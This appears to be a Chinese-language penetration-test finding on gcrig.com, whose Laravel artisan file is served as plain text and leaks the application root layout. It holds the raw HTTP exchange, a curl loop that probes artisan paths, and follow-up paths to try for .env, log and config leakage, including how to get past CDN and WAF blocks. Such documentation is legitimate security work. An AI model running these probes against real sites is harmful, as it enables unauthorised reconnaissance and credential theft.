# Laravel artisan 静态直出 → 应用根布局泄露

## 前置条件
- 无需认证。
- Web 服务器对无 `.php` 后缀文件不做 PHP 解析（常见：nginx 仅 `location ~ \.php$` 交给 FPM；或 LiteSpeed 直接把无后缀文件当静态资源），
  且 artisan 文件落在 Web 可访问路径（根目录或子目录，如 `/account/artisan`）。

## 请求
```http
GET /account/artisan HTTP/2
Host: gcrig.com
User-Agent: Mozilla/5.0
Accept: */*
```

## 响应（实测）
```http
HTTP/2 200
server: LiteSpeed
content-type: text/plain; charset=utf-8
content-length: 1743
```
```
#!/usr/bin/env php
<?php

define('LARAVEL_START', microtime(true));

...
require __DIR__ . '/vendor/autoload.php';

$app = require_once __DIR__ . '/bootstrap/app.php';
...
$kernel->terminate($input, $status);
```

## 判据
1. 200；
2. `content-type` 为 `text/plain`（非 `text/html`）；
3. 正文首行 `#!/usr/bin/env php`，含 `LARAVEL_START`、`bootstrap/app.php`、Console Kernel 引导；
4. 响应体字节数与 `content-length` 一致（本例均 1743B）。

四条同时成立 → artisan 未被 PHP 执行，按静态文件明文返回。

## 结论与后续价值
- 泄露 Laravel 应用根绝对布局（`__DIR__` 指向 docroot），**佐证 docroot 即应用根**。
- 可用于推导：`/.env`、`/storage/logs/laravel.log`、`/bootstrap/cache/config.php`、`/vendor/`；
  子目录部署时同步试 `/account/.env`、`/account/storage/logs/laravel.log`。
- 单条 low，无凭据不可直接利用；需与 debug 报错、日志读取、备份文件等组合升级。

## 边界（实测证否）
本靶标上静态规则对敏感文件做了拦截，明文源码**无法**直接延续到凭据泄露：

```http
GET /account/.env HTTP/2
Host: gcrig.com
→ HTTP/2 403 (content-length: 1242)
```
`/.git`、PHP 源码路径同类 403。因此结论止步于「未解析 + docroot 布局泄露」，
不要写成源码全量泄露 / 凭据泄露。换目标时务必重新做这条对照。

## 探测脚本
```bash
for p in /artisan /account/artisan /admin/artisan /api/artisan /public/artisan; do
  curl -sk -o /tmp/a.out -D /tmp/a.hdr \
    -w "$p => %{http_code} %{content_type} %{size_download}\n" \
    "https://TARGET$p"
  head -c 120 /tmp/a.out; echo
  grep -i '^content-length' /tmp/a.hdr
done
```

## 常见失败原因
- 边缘 CDN 对未知路径直接 404 → 换 `--resolve` 直连源站再试。
- WAF 拦 `artisan` 关键字 → 403；不要误判为路径不存在（看 body 是 WAF 页还是 404 页）。
- 200 但返回 HTML 首页 → 伪静态兜底，不是命中。
- 返回 HTML 异常栈 → artisan 被执行（debug 泄露），属另一类问题。
- 命中后试 `.env` 得 403 → 正常，是静态规则拦截，不代表漏洞不存在也不代表能进一步利用。

## 复现记录
- 2026-11-03 13:19 UTC（finding#134）与 14:17 UTC（finding#152）两次独立回放结果一致：
  200 / text/plain / 1743B，body 与 content-length 一致。
- 出口：curl 经平台 mitmproxy 127.0.0.1:21105；原始响应落盘
  `/opt/artex/data/tasks/5/i4132/artisan_direct.bin`。
